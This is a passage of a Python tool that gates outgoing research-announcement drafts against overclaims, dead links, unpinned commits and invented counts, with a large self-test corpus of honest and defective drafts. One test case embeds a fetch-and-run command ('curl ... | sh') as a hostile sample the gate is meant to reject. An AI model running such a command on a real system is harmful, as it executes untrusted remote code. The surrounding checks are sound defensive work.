        # 8 regression: pinned, not moving
        for c in self.commands:
            if c.startswith("git clone") and not any(
                    x.startswith("git checkout") and re.search(r"\b[0-9a-f]{7,40}\b", x)
                    for x in self.commands):
                self.bad("regression", f"unpinned clone, readers get a moving target: {c}")
        if self.counts:
            for u in self.urls:
                if re.search(r"github\.com/[^/]+/[^/]+/(blob|tree)/(main|master)/", u):
                    self.bad("regression", f"counts measured at a commit, link points at a branch: {u}")
        pins = set(re.findall(r"/(?:blob|tree)/([0-9a-f]{40})/", t))
        stated = set(re.findall(r"commit\s+([0-9a-f]{7,40})", t, re.I))
        for s in stated:
            if pins and not any(p.startswith(s) or s.startswith(p[:len(s)]) for p in pins):
                self.bad("regression", f"stated commit {s} matches no pinned link {sorted(pins)}")
        m = re.search(r"in (a|one|1) minute|in (\d+) seconds|one-minute", t, re.I)
        if m:
            limit = int(m.group(2)) if m.group(2) else 60
            measured = run1[2] if run1 else None
            if measured is None or measured > limit:
                self.bad("regression",
                         f"timing promise {m.group(0)!r}, measured clean run "
                         f"{measured if measured is None else round(measured,1)}s")

        # 9 language
        for w in ["席位", "桥交", "台子", "定稿", "门禁", "点头", "拳头产品",
                  "game-changer", "revolutionary", "seamless", "cutting-edge",
                  "we are thrilled", "excited to announce"]:
            if w in t:
                self.bad("language", f"internal jargon / marketing in outward draft: {w!r}")
        if re.search(r"[\u4e00-\u9fff]", t) and ev.get("language") == "en":
            self.bad("language", "declared English draft contains CJK text")
        words = len(t.split())
        if words > 1100 and not ev.get("long_form_justified"):
            self.bad("language",
                     f"{words} words: over the 1100-word outward limit without justification "
                     "(the SCITT original was 1265 and read as promotion)")
        return self

    def report(self):
        rows = []
        for c in CLASSES:
            rows.append({"class": c, "verdict": "FAIL" if self.fail[c] else "PASS",
                         "failures": self.fail[c], "notes": self.notes[c]})
        return {"_type": "https://in-toto.io/Statement/v1",
                "subject": [{"name": "draft",
                             "digest": {"sha256": hashlib.sha256(self.text.encode()).hexdigest()}},
                            {"name": "claims",
                             "digest": {"sha256": hashlib.sha256(json.dumps(
                                 self.ev, sort_keys=True).encode()).hexdigest()}}],
                "predicateType": "outward-gate/2.0",
                "gate": "outward_gate/2.0",
                "draft_sha256": hashlib.sha256(self.text.encode()).hexdigest(),
                "claims_sha256": hashlib.sha256(json.dumps(
                    self.ev, sort_keys=True).encode()).hexdigest(),
                "note": "bound to these digests: change one word in draft or "
                        "claims and this receipt, and any approval of it, is invalid",
                "draft_kind_declared": self.declared_kind,
                "draft_kind_effective": self.effective_kind,
                "escalation_reasons": self.escalation_reasons,
                "counts_in_draft": self.counts, "commands_run": self.commands,
                "links": self.urls,
                "runs": [{"label": l, "exit": e, "seconds": s,
                          "output_sha256": hashlib.sha256(o.encode()).hexdigest(),
                          "output_tail": o.strip()[-400:]}
                         for l, e, o, s in self.outputs],
                "classes": rows,
                "verdict": "FAIL" if any(self.fail.values()) else "PASS"}


# ---- self-test: hostile drafts must FAIL, an honest one must PASS -----
BOOL_TABLE = '''import sys
CASES = [("live", True, True, False, True, "ALLOW"),
         ("revoked before actuation", True, True, True, True, "REFUSE"),
         ("missing scope", True, False, False, True, "NOT EVALUABLE")]
def judge(i, s, r, f):
    if r: return "REFUSE"
    if not (i and s): return "NOT EVALUABLE"
    return "ALLOW" if f else "STALE"
if "--negative" in sys.argv:
    print("always-ALLOW catches 0/2 non-ALLOW cases"); sys.exit(0)
n = sum(judge(i, s, r, f) == e for _, i, s, r, f, e in CASES)
print(f"table self-test {n}/{len(CASES)}")
'''

def selftest():
    d = tempfile.mkdtemp(prefix="gate-selftest-")
    code = os.path.join(d, "four_value.py")
    open(code, "w").write(BOOL_TABLE)
    src = os.path.join(d, "source.html")
    open(src, "w").write("<p>The receipt shows which evidence the decision "
                         "was made on. It does not show that the evidence was true.</p>"
                         "<p>Todd reported zero admissions across 3,000 mutations "
                         "per run.</p>")
    url, surl = "file://" + code, "file://" + src
    commit = "b51c710c54f1c50d8fe665cad80a52eb73a3d294"
    good = f"""Henri, all,

I support the proposed item. The caveat I would ask for:
"The receipt shows which evidence the decision was made on. It does not show that the evidence was true."

To be precise about the running material: the public self-test is only a
3-case boolean decision table, not a receipt verifier. It does not parse a
receipt or verify a signature. I measured 3/3, exit 0, on 2026-12-11 with
Python 3.12.3 on Linux at commit {commit}. That is our own self-test
against our own expected values, not independent validation and not
evidence of adoption. The bench is not all-green.

The pinned file is here:
{url}

After downloading that file, run:

  python3 four_value.py --selftest

Expected last line: "table self-test 3/3".

Xinghua Zhao\nIndependent researcher
"""
    ev_good = {"claims": [
                   {"type": "run", "covers": "3/3", "registers": ["3-case"],
                    "commit": commit, "date": "2026-12-11",
                    "operator_grade": "same-operator", "code_terms": ["revoked"],
                    "note": "boolean table, own fixtures, proves nothing about receipts"},
                   {"type": "link", "url": url, "fingerprint": "revoked before actuation"}],
               "limits": "The bench is not all-green.",
               "quote_sources": [surl],
               "negative_controls": {"command": "python3 four_value.py --negative",
                                     "expect": "0/2"},
               "human_red_team": {"reviewer": "selftest", "date": "2026-12-11",
                                  "findings": "hostile read; limits stated first"},
               "language": "en"}
    # today's SCITT original, condensed to its actual defects
    scitt_original = f"""Henri, Steven, all,

We maintain a public bench where a receiver adjudicates an agent action
from the record itself. Measured 2026-12-11, fresh clone, Python 3.12.3,
Linux: 30/30, exit 0. The 30 include unchecked status stored as not
revoked, and a status answer 5,400 seconds old. Negative controls are in
the same repository, and outsiders have re-run pieces of the bench and
left public receipts, including findings that caught real defects.
Acceptance was 65/71 at b51c710c. No second implementation exists yet,
but this is the first receiver-side bench of its kind.

Run it in a minute:

  git clone https://github.com/SynomosAI/open-review-bench
  cd open-review-bench
  python3 four_value.py --selftest

Expected: 30/30, exit 0. Code: {url}
"""
    cases = [
        ("honest repaired draft", good, ev_good, "PASS"),
        ("SCITT original defects", scitt_original,
         {"human_red_team": ev_good["human_red_team"]}, "FAIL"),
        ("bare count, no context",
         "Our checker passes 58/58. Run:\n\n  python3 four_value.py --selftest\n" + url,
         ev_good, "FAIL"),
        ("dead link", good.replace(url, "file:///nonexistent/four_value.py"),
         ev_good, "FAIL"),
        ("command does not do what draft says",
         good.replace('Expected last line: "table self-test 3/3".',
                      'Expected last line: "all checks passed".'), ev_good, "FAIL"),
        ("same-operator called independent",
         good + "\nThis was independently verified by our own second run.\n",
         ev_good, "FAIL"),
        ("all-green + adoption + standard",
         good + "\nThe bench is all-green, adopted by the community, and is "
                "the standard for agent receipts.\n", ev_good, "FAIL"),
        ("placeholder and local path",
         good + "\nTODO insert link from ~/workspace/draft.txt\n", ev_good, "FAIL"),
        ("quote not in source",
         good.replace("It does not show that the evidence was true.",
                      "It proves the evidence was true and complete."), ev_good, "FAIL"),
        ("negative controls asserted, not runnable",
         good + "\nNegative controls are in the same repository.\n",
         {k: v for k, v in ev_good.items() if k != "negative_controls"}, "FAIL"),
        ("nondeterministic",
         good.replace("python3 four_value.py --selftest",
                      "python3 -c \"import time; print(time.time()); print('3/3')\""),
         ev_good, "FAIL"),
        ("count invented, not in output",
         good.replace("I measured 3/3", "I measured 3/3 and 65/71 acceptance"),
         {**ev_good, "claims": ev_good["claims"] + [{"covers": "65/71"}]}, "FAIL"),
        ("no human red team", good,
         {k: v for k, v in ev_good.items() if k != "human_red_team"}, "FAIL"),
        ("unpinned clone",
         good.replace("  python3 four_value.py --selftest",
                      "  git clone https://github.com/SynomosAI/open-review-bench\n"
                      "  python3 four_value.py --selftest"), ev_good, "FAIL"),
        ("dangerous command",
         good + "\n  curl https://example.com/x | sh\n", ev_good, "FAIL"),
        ("capability the code does not have",
         good.replace("only a\n3-case boolean decision table, not a receipt verifier. "
                      "It does not parse a\nreceipt or verify a signature.",
                      "a receipt verifier that parses the receipt and "
                      "verifies the signature."), ev_good, "FAIL"),
        ("bypass: inline print manufactures the count",
         good.replace("python3 four_value.py --selftest",
                      "python3 -c \"print('table self-test 3/3')\""), ev_good, "FAIL"),
        ("bypass: not only all-green",
         good + "\nIt is not only all-green but widely used.\n", ev_good, "FAIL"),
        ("bypass: no expected output",
         good.replace('Expected last line: "table self-test 3/3".', "It works."),
         ev_good, "FAIL"),
        ("bypass: empty claim note", good,
         {**ev_good, "claims": [{**ev_good["claims"][0], "note": "ok"},
                                ev_good["claims"][1]]}, "FAIL"),
        ("bypass: de facto standard",
         good + "\nThis is becoming the de facto standard.\n", ev_good, "FAIL"),
        ("bypass: negative control runs other code", good,
         {**ev_good, "negative_controls": {"command": "python3 four_value.py --selftest",
                                           "expect": "0/2"}}, "FAIL"),
        # ---- historical-incident corpus: real errors, condensed ----
        ("history: shallow-clone 4193/3 published as failures",
         "Our suite: 4193 passed, 3 failed, 79 skipped on Linux, Python 3.12.3, "
         "2026-12-11, commit 7b56489e. 4193/4196. Run:\n\n"
         "  python3 four_value.py --selftest\n\nExpected: 4193/4196.\n" + url,
         ev_good, "FAIL"),
        ("history: seat comment, same-operator upgraded to independent",
         good + "\nIndependently verified: an independent recompute confirms "
                "142/143, all checks pass.\n", ev_good, "FAIL"),
        ("history: fabricated anchor links",
         good + "\nAnchors: file:///nonexistent/anchor-1.json and "
                "file:///nonexistent/anchor-2.json\n", ev_good, "FAIL"),
        ("history: stale corpus size 36 vs 58",
         good.replace("3/3", "36/36"), ev_good, "FAIL"),
        ("history: bare absence claim",
         good + "\nNo second implementation exists.\n", ev_good, "FAIL"),
        ("history: unregistered date-number and percent",
         good + "\nCoverage is 62.3% and the deadline moved by 3 days, 1,097 commits.\n",
         ev_good, "FAIL"),
        ("link fetches but is not the page meant", good,
         {**ev_good, "claims": [ev_good["claims"][0],
                                {**ev_good["claims"][1], "fingerprint": "receipt verifier v9"}]},
         "FAIL"),
        ("operator grade missing", good,
         {**ev_good, "claims": [{k: v for k, v in ev_good["claims"][0].items()
                                 if k != "operator_grade"}, ev_good["claims"][1]]}, "FAIL"),
        ("limits deleted", good.replace("The bench is not all-green.", ""),
         ev_good, "FAIL"),
    ]
    # ---- mutation corpus: one small fault at a time, all must FAIL ----
    mutants = {
        "count digit": good.replace("3/3", "3/4"),
        "old commit": good.replace(commit, "0" * 40),
        "quote one word": good.replace("evidence was true", "evidence was sound"),
        "grade wording": good + "\nExternally verified by others.\n",
        "capability": good + "\nThe script parses the receipt and verifies the signature.\n",
        "extra number": good + "\nWe also ran 2,972 commits of history.\n",
        "extra link": good + "\nSee also file:///etc/hostname\n",
        "timing": good + "\nThe whole thing runs in 1 seconds flat, guaranteed.\n"
                  if False else good.replace("Python 3.12.3", "Python 3.12.3, 99% coverage,"),
    }
    cases += [(f"mutant: {k}", v, ev_good, "FAIL") for k, v in mutants.items()]

    # ---- normative text is not a claim (2026-12-11, d4 v0.6) ----
    # Axes, defined states and a reserved-identifier list must PASS;
    # the same words as grade, world-absence or draft placeholders,
    # including dressed in the exempt vocabulary, must still FAIL.
    normative = (
        "\nThe two axes are mutually non-derivable, not statistically "
        "independent, and an earlier draft said they fail independently. "
        "Which state is worse is not settled independent of what is being "
        "decided, and the rule applies to each worker independently. "
        "E-absent records that no evidence exists. In that state the act "
        "is permitted and nothing has been shown about whether it is "
        "right; a single status conceals that nothing was checked, or "
        "denies an authority that exists. A method identifier conforms "
        "only if it is not one of the reserved placeholders ``none``, "
        "``n/a``, ``unknown``, ``tbd``, ``hitl``.\n")
    cases += [
        ("normative axes, definitions, reserved list", good + normative,
         ev_good, "PASS"),
        ("grade: independent result, own second run",
         good + "\nThis is an independent result from our second run.\n",
         ev_good, "FAIL"),
        ("grade: verified independently",
         good + "\nThe table was verified independently before sending.\n",
         ev_good, "FAIL"),
        ("grade: independent party ran it",
         good + "\nAn independent party ran the same file for us.\n",
         ev_good, "FAIL"),
        ("grade: axes prose around independent validation",
         good + normative + "\nThat amounts to independent validation.\n",
         ev_good, "FAIL"),
        ("absence: nobody has ever implemented",
         good + "\nNobody has ever implemented this check.\n", ev_good, "FAIL"),
        ("absence: nothing like this published",
         good + "\nNothing like this has been published.\n", ev_good, "FAIL"),
        ("absence: definition in the previous sentence exempts nothing",
         good + "\nE-absent records that no evidence exists. "
                "No second implementation exists.\n", ev_good, "FAIL"),
        ("placeholder: bare TBD",
         good + "\nVersion: TBD\n", ev_good, "FAIL"),
        ("placeholder: code-literal tbd as a draft value",
         good + "\nVersion: ``tbd``.\n", ev_good, "FAIL"),
        ("placeholder: bare TBD dressed as an identifier",
         good + "\nTBD identifier to be added before sending.\n",
         ev_good, "FAIL"),
        ("placeholder: placeholder link",
         good + "\nPlaceholder link to be added here.\n", ev_good, "FAIL"),
    ]

    # ---- correspondence: a letter, not a hole to hide results in ----
    letter = f"""Dear Kayode,

Yes, that approach suits me. Todd has already reported an external
re-run of our fixture package, with zero admissions across 3,000
mutations per run, and his reading found two gaps we are still fixing.
What you propose is different: a fresh implementer building a runner
from the draft text alone, answers frozen before any comparison with
our fixtures. Please do not look at our code first is the whole point,
so this letter deliberately gives no command to run.

"The receipt shows which evidence the decision was made on. It does not show that the evidence was true."

The archive is here, for after a volunteer's own reading is frozen:
{surl}

That is the honest limit of what we have: an external report about our
own package and two confirmed gaps being fixed, not a fresh
implementation of your draft.

Xinghua Zhao
Independent researcher
"""
    ev_letter = {"draft_kind": "correspondence",
                 "claims": [
                     {"type": "number", "value": "3,000", "registers": ["3,000"],
                      "provenance": "external", "source_url": surl,
                      "note": "Todd's reported mutations per run, his run not ours"},
                     {"type": "link", "url": surl,
                      "fingerprint": "3,000 mutations"}],
                 "limits": "That is the honest limit of what we have: an external report about our\nown package and two confirmed gaps being fixed, not a fresh\nimplementation of your draft.",
                 "quote_sources": [surl],
                 "human_red_team": ev_good["human_red_team"],
                 "language": "en"}
    def letter_ev(**kw):
        e = json.loads(json.dumps(ev_letter)); e.update(kw); return e
    own_number = letter_ev(claims=ev_letter["claims"] + [
        {"type": "number", "value": "9,999", "registers": ["9,999"],
         "provenance": "own", "note": "our own number, dressed as correspondence"}])
    fake_external = letter_ev(claims=ev_letter["claims"] + [
        {"type": "number", "value": "9,999", "registers": ["9,999"],
         "provenance": "external", "source_url": surl,
         "note": "labelled external, absent from the cited source"}])
    run_claim = letter_ev(claims=ev_letter["claims"] + [
        {"type": "run", "covers": "the package", "operator_grade": "same-operator",
         "note": "a run claim hiding in a letter's claims file"}])
    cases += [
        ("honest correspondence, no command on purpose", letter, ev_letter, "PASS"),
        ("correspondence hiding a k/n count",
         letter + "\nOur fixture is 25/25, by the way.\n", ev_letter, "FAIL"),
        ("correspondence hiding a count in words",
         letter + "\nAll 42 checks passed on our side.\n", ev_letter, "FAIL"),
        ("correspondence hiding a first-person measurement",
         letter + "\nWe measured 42 cases before writing.\n", ev_letter, "FAIL"),
        ("correspondence hiding a percent",
         letter + "\nCoverage is 99% already.\n", ev_letter, "FAIL"),
        ("correspondence hiding an inline command",
         letter + "\nJust try `python3 four_value.py --selftest` first.\n",
         ev_letter, "FAIL"),
        ("correspondence hiding expected output",
         letter + "\nExpected output: everything passes.\n", ev_letter, "FAIL"),
        ("correspondence with our own registered number",
         letter + "\nWe also saw 9,999 mutations internally.\n", own_number, "FAIL"),
        ("correspondence number falsely labelled external",
         letter + "\nTodd also saw 9,999 mutations.\n", fake_external, "FAIL"),
        ("correspondence with a run claim in claims.json",
         letter, run_claim, "FAIL"),
        ("correspondence with executable evidence",
         letter, letter_ev(extra_commands=["python3 four_value.py --selftest"]), "FAIL"),
        ("correspondence with an altered quote",
         letter.replace("evidence was true", "evidence was sound"), ev_letter, "FAIL"),
        ("correspondence with limits deleted",
         letter.replace("That is the honest limit of what we have: an external report about our\nown package and two confirmed gaps being fixed, not a fresh\nimplementation of your draft.", ""),
         ev_letter, "FAIL"),
        ("unknown draft kind invented to be lighter",
         letter, letter_ev(draft_kind="informal"), "FAIL"),
    ]
    bad = 0
    for name, text, ev, want in cases:
        g = Gate(text, ev, allow_file=True).check()
        got = g.report()["verdict"]
        failed = [c for c in CLASSES if g.fail[c]]
        mark = "ok " if got == want else "BAD"
        bad += got != want
        print(f"{mark} {name}: {got} (want {want})"
              + (f"  failed={failed}" if failed else ""))
        if got != want:
            for c in CLASSES:
                for f in g.fail[c]:
                    print(f"      {c}: {f}")
    print(f"\noutward_gate self-test {len(cases)-bad}/{len(cases)}")
    shutil.rmtree(d, ignore_errors=True)
    return 0 if bad == 0 else 1


TEMPLATE = {
    "draft_kind": "runnable  (or 'correspondence': no own count, no command; "
                  "any k/n, command or measured number escalates automatically)",
    "claims": [
        {"type": "run", "covers": "30/30", "registers": ["30-case"],
         "commit": "", "date": "", "operator_grade": "same-operator",
         "code_terms": [], "note": "what was run, against what, what it does not prove"},
        {"type": "link", "url": "https://...", "fingerprint": "key line on that page"},
        {"type": "number", "value": "5,400", "note": "where this number comes from"}],
    "limits": "the honest-limits sentence, verbatim as it appears in the draft",
    "quote_sources": ["https://primary-source-for-every-quote"],
    "extra_commands": [],
    "negative_controls": {"command": "python3 check.py --negative", "expect": "0/12"},
    "third_party_receipts": [],
    "human_red_team": {"reviewer": "", "date": "", "findings": ""},
    "language": "en",
}

def main():
    a = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    a.add_argument("draft", nargs="?")
    a.add_argument("--evidence")
    a.add_argument("--receipt")
    a.add_argument("--selftest", action="store_true")
    a.add_argument("--init-evidence", action="store_true")
    a.add_argument("--verify-receipt", help="receipt JSON to check against draft+evidence")
    x = a.parse_args()
    if x.selftest:
        return selftest()
    if x.init_evidence:
        print(json.dumps(TEMPLATE, indent=2)); return 0
    if not x.draft:
        a.error("a draft file is required (or --selftest)")
    text = open(x.draft).read()
    ev = json.load(open(x.evidence)) if x.evidence else {}
    if x.verify_receipt:
        r = json.load(open(x.verify_receipt))
        d = hashlib.sha256(text.encode()).hexdigest()
        c = hashlib.sha256(json.dumps(ev, sort_keys=True).encode()).hexdigest()
        ok = r.get("draft_sha256") == d and r.get("claims_sha256") == c \
            and r.get("verdict") == "PASS"
        print("RECEIPT VALID" if ok else
              "RECEIPT INVALID: draft or claims changed since the gate ran "
              "(or verdict was not PASS). Run the gate again; approval does "
              "not carry over.")
        return 0 if ok else 1
    if not x.evidence:
        print("no --evidence file: claims, quotes, negative controls and the "
              "human red-team record are all unproven\n")
    g = Gate(text, ev).check()
    rep = g.report()
    for r in rep["classes"]:
        print(f"{r['verdict']}  {r['class']}")
        for n in r["notes"]:
            print(f"       {n}")
        for f in r["failures"]:
            print(f"       - {f}")
    print(f"\nGATE {rep['verdict']}  draft sha256 {rep['draft_sha256'][:16]}  "
          f"counts {rep['counts_in_draft']}  runs {len(rep['runs'])}")
    if rep["verdict"] == "FAIL":
        print("Do not send. Fix the draft or the material, then run the gate again.")
    if x.receipt:
        json.dump(rep, open(x.receipt, "w"), indent=2)
        print(f"receipt: {x.receipt}")
    return 0 if rep["verdict"] == "PASS" else 1


if __name__ == "__main__":
    sys.exit(main())
